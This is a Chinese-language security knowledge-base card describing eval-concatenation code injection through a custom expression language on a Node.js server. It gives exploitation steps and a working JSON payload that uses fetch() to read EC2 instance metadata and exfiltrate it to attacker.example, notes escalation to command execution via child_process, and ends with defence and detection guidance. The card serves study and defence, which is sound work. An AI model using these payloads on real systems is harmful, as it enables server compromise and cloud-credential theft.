---
id: web-nodejs-expression-language-eval-concat-semicolon-injection
title: 自定义表达式语言函数的 eval 拼接注入：分号字符串参数把 JS 语句拼进 eval，在 Node.js 服务端执行任意 JS（fetch SSRF 读 EC2 元数据凭证）
type: scenario
domain: web
path: web/nodejs
technique: expression-language-eval-concat-semicolon-injection
tags:
- nodejs
- eval
- code-injection
- expression-language
- ssrf
- fetch
- aws-metadata
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1421
  verified_at: '2026-12-20T11:34:49+08:00'
  notes: 已对照原文全文与 2 张截图核对 Union() eval 拼接、分号参数与布尔 oracle、fetch SSRF 外带及 IMDS 凭证链路；原文未演示 child_process RCE（卡内已标注为延伸）；未在目标环境复现。
url: /docs/web/nodejs/web-nodejs-expression-language-eval-concat-semicolon-injection/
draft: false
kb_aliases:
- 表达式语言 eval 注入
- 宏语言 eval 拼接注入
- Union 函数 eval 注入
- 自定义语言代码注入
- 服务端表达式注入
---

## 一句话结论

当服务端用 JavaScript 实现的自定义表达式/宏语言把用户可控表达式（如 JSON 请求体的 `operation` 字段）解析成函数调用，而某个 helper 用 `eval(value + symbol + arg)` 把参数直接拼成 JS 源码求值时，攻击者可在该语言的字符串参数里用 `;` 拼出任意 JS 语句，在 Node.js 进程内获得代码执行；原文借此用 `fetch()` 做 SSRF，读取 EC2 元数据里的 IAM 临时凭证并接管 AWS 账号。

## 原理

- 入口有一层自定义语言解析：直接塞纯 JS 会被拦截（如 `alert()` 报 `Function 'alert' is not defined`，`a=1` 报 `Parse error`），但语言自带函数可以调用，且响应是布尔 oracle——表达式为真返回数据行，为假返回空数组 `[]`，语法错返回 400 `Parse error`。
- 缺陷在 helper 内部：`Union()` 依次取出 `value`、`symbol` 和后续参数，对每个后续参数执行 `eval(value + symbol + arg)`，本意是求值 `1 < 3` 这类比较。它没有校验 `symbol` 的类型与内容，而 `symbol` 正是攻击者可控的字符串，被直接拼进 eval 的源码。
- 该语言的函数参数用 `;` 分隔、字符串字面量在传给 helper 前已去掉引号：`Union('1';'<';'3')` 实际执行 `eval("1" + "<" + "3")` 即 `1<3`，返回真；`Union('1';'>';'3')` 返回 `[]`。
- 注入：把第二段写成带 `;` 的字符串 `'2;fetch(...).then(...);'`，宏语言解析时引号内的 `;` 只是字符串内容，不会分割参数；进到 eval 后拼接成 `12;fetch(...).then(...);3`，`;` 把原比较表达式拆开，中间成为独立语句执行。前后的 `12`/`3` 只是无害的表达式语句，最终 eval 返回 `3`（真），所以响应仍返回数据，外带请求是异步发出的。
- 执行上下文是 Node.js 服务端而不是浏览器：`document`/DOM/HTML 注入无效，`XMLHttpRequest` 也无效（浏览器 API），而运行环境里有 `fetch()`（Node.js 18+ 内置全局 fetch，或目标自行 polyfill 的 node-fetch）且没有同源/CORS 限制，`fetch('https://attacker/')` 直接在服务端发出请求 → SSRF。
- eval 在当前进程作用域执行，拥有完整 Node.js 能力：除 fetch 外，理论上可用 `process.mainModule.require('child_process')` 一类写法升级为命令执行（原文只演示到 fetch SSRF，未演示 RCE）。

## 触发条件

- 服务端运行 Node.js，使用 JavaScript 实现的自定义表达式/宏语言，把请求参数（原文为 POST JSON 的 `operation` 字段，正常值形如 `( Year( CurrentDate() ) > 2017 )`）当表达式解析并求值。
- 语言实现中某个 helper 把用户可控字符串用 `+` 拼进 `eval()`（或 `Function()`）而无类型白名单/转义。
- 攻击者能访问该表达式入口（原文为登录态接口，带 Cookie）并能观察响应（真/假/解析错误），以便调试注入。
- 运行环境存在可用的 `fetch`（Node.js 18+ 内置或 polyfill）；若只有 `http`/`https` 核心模块，可改用 `process.mainModule.require('http')` 发起请求。

## 利用步骤

1. 从流量中定位表达式入口，例如 POST JSON 的 `operation` 字段。
2. 手工 fuzz 语法：纯 JS 被拒说明有语法层；`Union('1';'<';'3')` 有数据、`Union('1';'>';'3')` 为 `[]`，确认参数用 `;` 分隔、响应是布尔 oracle、函数参数会被去引号传入 helper。
3. 找 eval 拼接 breakout：第二参数写成 `'2;<JS>;'` 放进单引号字符串 → eval 得到 `12;<JS>;3`。
4. 确认执行上下文：注入 `fetch('https://attacker/')` 看自己服务器日志；`document`/XHR 无效说明是 Node 服务端。
5. 盲打外带：`fetch(目标).then(res=>res.text()).then(r=>fetch('https://attacker/?r='+r))` 把第一跳响应送给攻击者（详见关联卡）。
6. 打云元数据：`fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>')` 外带出 AccessKeyId/SecretAccessKey/Token，配置 `AWS_SESSION_TOKEN` 后用 AWS CLI 接管账号（详见关联卡）。

## PoC

```js
// 缺陷本质（简化示意）：helper 把用户可控的 symbol 直接拼进 eval
function Union(value, symbol, ...args) {
  return args.some(arg => {
    try { return eval(value + symbol + arg) } catch (e) { return false }
  })
}
// Union('1','<','3') -> eval("1" + "<" + "3") -> 1<3
```

```json
// 完整 payload：POST JSON 的 operation 字段（https://attacker.example 为攻击者服务器）
{
  "operation": "Union('1';'2;fetch(\"http://169.254.169.254/latest/meta-data/\").then(res=>res.text()).then((r)=>fetch(\"https://attacker.example/?r=\"+r));';'3')"
}
```

```text
# 布尔 oracle 验证（原文测试）
operation = Union('1';'<';'3')  -> 返回有效数据（真）
operation = Union('1';'>';'3')  -> []
operation = alert()             -> 400 Function 'alert' is not defined（纯 JS 不能直接注入）
```

## 变体与关联

- 变体：环境没有全局 fetch 时，用 `require('http').get(...)` / `process.mainModule.require('http')` 发起请求；同一注入点也能用 `process.mainModule.require('child_process').execSync(...)` 升级为 RCE（原文未演示，属延伸）。
- 变体：不同自定义语言的参数分隔符、引号与转义规则不同，先手工 fuzz 语法（借助 Parse error 与真假 oracle），再找 helper 里的 `eval` 拼接点；payload 中要避免在引号外出现 `;` 或引号，以免被宏语言解析器截断。
- 关联：[[web-generic-ssrf-js-fetch-promise-chain-blind-response-exfil]]（本注入点下的盲 SSRF 外带 payload）、[[cloud-metadata-ssrf-imdsv1-iam-credential]]（拿到 IMDS 临时凭证后的 AWS API 接管步骤）、[[web-nodejs-ssji-eval-function-command-execution]]（Node.js eval/Function 代码注入通用卡）、[[web-nodejs-eval-math-constructor-allowlist-bypass]]、[[web-nodejs-js-keyword-regex-string-construction-bypass]]（eval 过滤绕过）。
- 边界：若语言对 helper 参数做类型校验（如 symbol 必须是 `<`/`>` 等运算符白名单）、对表达式做 AST 校验，或 eval 跑在真正隔离的沙箱里，则注入不成立或需先完成沙箱逃逸。

## 检测与防御

- 防御：禁止 `eval`/`new Function` 拼接用户输入；表达式语言应实现 AST 解释器，helper 的运算符参数用枚举白名单校验，而不是把字符串交给 JS eval。
- 防御：自定义语言/宏引擎的输入按不可信处理；Node 进程最小权限，限制出站网络（尤其 169.254.169.254/169.254.170.2 等链路本地与元数据地址），不需要 AWS API 的实例不绑 IAM 角色、强制 IMDSv2。
- 检测：代码审计/源码扫描 `eval(` 与字符串 `+` 拼接；WAF 与访问日志对 `operation` 等表达式参数中出现 `fetch(`、`require(`、`process.`、`constructor` 等关键字告警；监控服务端异常出站请求和对 `169.254.169.254` 的访问。
